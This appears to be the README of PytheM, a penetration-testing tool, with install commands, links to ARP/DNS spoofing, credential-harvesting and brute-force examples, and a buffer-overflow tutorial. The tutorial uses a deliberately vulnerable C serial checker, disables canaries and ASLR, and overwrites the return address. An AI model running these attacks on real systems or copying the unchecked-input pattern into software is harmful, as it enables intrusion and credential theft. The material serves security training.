#Installation

- $sudo apt-get update

- $sudo apt-get install libasound-dev libjack-jackd2-dev portaudio19-dev python-pyaudio build-essential python-dev libnetfilter-queue-dev libespeak1 libffi-dev libssl-dev

- $sudo git clone https://github.com/m4n3dw0lf/PytheM/

- $cd PytheM

- $sudo pip install -r requirements.txt 

Now you are ready to rock:<br /> 
- $sudo ./pythem

# [Examples](https://github.com/m4n3dw0lf/PytheM/wiki/Examples#examples)

- [ARP spoofing - Man-in-the-middle HTTP](https://github.com/m4n3dw0lf/PytheM/wiki/Examples#arp-spoofing---man-in-the-middle-http).
- [ARP+DNS spoof - fake page redirect to credential harvester](https://github.com/m4n3dw0lf/PytheM/wiki/Examples#arpdns-spoof---fake-page-redirect-to-credential-harvester).
- [SSH Brute-Force attack](https://github.com/m4n3dw0lf/PytheM/wiki/Examples#ssh-brute-force-attack).
- [Web page formulary brute-force](https://github.com/m4n3dw0lf/PytheM/wiki/Examples#web-page-formulary-brute-force).
- [URL content buster](https://github.com/m4n3dw0lf/PytheM/wiki/Examples#url-content-buster).

# Exploit Development with PytheM

- [Exploit Development 1: Overwriting Instruction Pointer](https://github.com/m4n3dw0lf/PytheM/wiki#exploit-development-1-overwriting-instruction-pointer)

```
#Exploit Development

##Exploit Development 1: Overwriting Instruction Pointer

- Vulnerable Serial-Key C program.
```
//Disable Canaries, Compile: gcc serial.c -fno-stack-protector -o serial
//Disable ASLR, echo 0 > /proc/sys/kernel/randomize_va_space

#include <stdlib.h>
#include <stdio.h>
#include <string.h>

int valid_serial(char *psz){
	size_t len = strlen(psz);
	unsigned total = 0;
	size_t i;
	if (len < 10)
		return 0;
	for(i = 0; i < len ; i++){
		if ((psz[i] < '0') || (psz[i] > 'z' ))
			return 0;

		total += psz[i];
	}
	if (total % 853 == 83)
		return 1;
	return 0;
}

int validate_serial(){
	char serial[24];
	fscanf(stdin, "%s", serial);
	if (valid_serial(serial))
		return 1;
	else
		return 0;
}

int do_valid_stuff(){
	printf("The serial number is valid!\n");
	// do serial-restricted, valid stuff here.
	exit(0);
}

int do_invalid_stuff(){
	printf("Invalid serial number!\nExiting\n");
	exit(1);
}

int main(int argc, char *argv[] ){
	if(validate_serial())
		do_valid_stuff();
	else
		do_invalid_stuff();
	return 0;
}
```

- commands:
```
 pythem> gcc serial.c -fno-stack-protector -o serial
 
 pythem> ./serial
 123456
 Invalid serial number!
 Exiting

 pythem> gdb ./serial

 (gdb) disas main
 Dump of assembler code for function main:
              ...
 callq  0x400723 <do_valid_stuff>
              ...
 
 (gdb) quit
 
 pythem> set file ./serial
 
 pythem> fuzz stdin
              ...
 [*] Sending buffer with lenght: 39
              ...
 [*] Child program exited with code 1

 [*] Hit enter to continue.

 [*] Sending buffer with lenght: 40

 [*] Sending buffer with lenght: 41


 [*] Child program crashed with SIGSEGV
 ^C
 
 pythem> xploit stdin
 
 xploit> set arch x64
 
 xploit> set offset
 [+] Enter the offset (number of 'A's): 40
 xploit> set return-addr
 [+] Return address:0x400723
 
 xploit> xploit
 [+] Writing payload into buffer.txt

 [*] Sending buffer with lenght: 58

 The serial number is valid!

 Exiting 
```
